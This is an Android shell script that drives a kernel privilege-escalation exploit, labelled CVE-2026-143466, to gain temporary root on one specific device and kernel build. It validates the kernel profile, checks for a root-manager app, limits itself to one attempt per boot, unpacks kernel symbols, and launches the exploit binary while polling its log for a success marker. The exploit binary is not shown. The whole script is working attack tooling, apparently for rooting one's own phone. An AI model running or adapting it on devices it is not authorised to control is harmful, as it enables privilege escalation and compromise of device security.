#!/system/bin/sh
# CVE-2026-143466 temporary-root runner for PD2505 / 17.1.12.9 (6.12.81).
#
# Runs as shell (uid 2000) through Shizuku.  One attempt per boot:
# the harness parent parks forever holding stale children, so never kill it.
# A full reboot is required before a second attempt.
cd "$(dirname "$0")" || exit 1
WORK=$(pwd)
LOG="$WORK/run.log"
BIN="$WORK/cve143466"
PROFILE="$WORK/profile.json"
KSYM_GZ="$WORK/ksyms_raw.txt.gz"
KSYM=/data/local/tmp/ksyms_raw.txt
: > "$LOG"

echo "=== CVE-2026-143466 temp root (PD2505 / 6.12.81) ==="
echo "workdir=$WORK"
echo "harness_version=1.14"
echo "kernel=$(uname -r)"
echo "uid=$(id -u) selinux=$(getenforce 2>/dev/null || cat /sys/fs/selinux/enforce 2>/dev/null)"
echo "---"

EXPECT=$(grep -m1 '"release"' "$PROFILE" | cut -d'"' -f4)
if [ -z "$EXPECT" ]; then
    echo "ERR=profile_parse"
    exit 2
fi
if [ "$(uname -r)" != "$EXPECT" ]; then
    echo "ERR=kernel_mismatch"
    echo "expected=$EXPECT"
    echo "running=$(uname -r)"
    exit 2
fi
if ! pm path me.yuki.fina >/dev/null 2>&1; then
    echo "ERR=fina_missing package=me.yuki.fina"
    echo "请先安装 FinaSU 2.0.5（包名 me.yuki.fina）"
    exit 2
fi
if ! "$BIN" --check-profile; then
    echo "ERR=profile_check"
    exit 2
fi
echo "PROFILE_OK"

if [ "$1" = "--check" ]; then
    echo "CHECK_OK"
    exit 0
fi

# Boot-scoped one-shot marker.  /proc/sys/kernel/random/boot_id changes on a
# full reboot, so the marker naturally expires after the required reboot.
BID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
[ -n "$BID" ] || BID=unknown
MARK="$WORK/attempt_$BID"
if [ -f "$MARK" ]; then
    echo "ERR=already_attempted_this_boot boot_id=$BID"
    echo "本 boot 已运行过 143466 链；请完整重启后再试（不要软重启）。"
    exit 3
fi
touch "$MARK"

gzip -dc "$KSYM_GZ" > "$KSYM.tmp" || {
    echo "ERR=ksyms_decompress"
    exit 2
}
mv "$KSYM.tmp" "$KSYM"
echo "KSYMS_READY $(wc -l < "$KSYM" | tr -d ' ') entries"

echo "START K=480 S=4060"
echo "harness_log=$LOG"
echo "不要杀后台进程；失败或成功后请完整重启。"
# Harness stdout/stderr go to run.log only.  The loop below streams new bytes
# to this shell's stdout (captured by the app) and waits for a marker.
VMTRIG=1 "$BIN" --profile "$PROFILE" 480 4060 >> "$LOG" 2>&1 &
off=0
i=0
# The first-write oracle walks up to K=480 children and waits ~2 s per miss,
# so a full attempt can take ~16 min.  Do not cut the harness off early.
while [ "$i" -lt 1200 ]; do
    size=$(wc -c < "$LOG" | tr -d ' ')
    if [ "$size" -gt "$off" ]; then
        tail -c +$((off + 1)) "$LOG" | head -c $((size - off))
        off=$size
    fi
    if grep -q 'LATE_LOAD_END live=1' "$LOG" 2>/dev/null; then
        echo ""
        echo "RUN_OK live=1"
        cat /data/local/tmp/endgame_result.txt 2>/dev/null
        exit 0
    fi
    if grep -q 'LATE_LOAD_END live=0' "$LOG" 2>/dev/null; then
        echo ""
        echo "RUN_FAIL live=0"
        exit 1
    fi
    if grep -q 'PARKED_FAIL' "$LOG" 2>/dev/null; then
        echo ""
        echo "RUN_FAIL parked_fail"
        exit 1
    fi
    sleep 1
    i=$((i + 1))
done

echo ""
echo "RUN_TIMEOUT (attempt left alive; do not kill; reboot to clean)"
exit 2
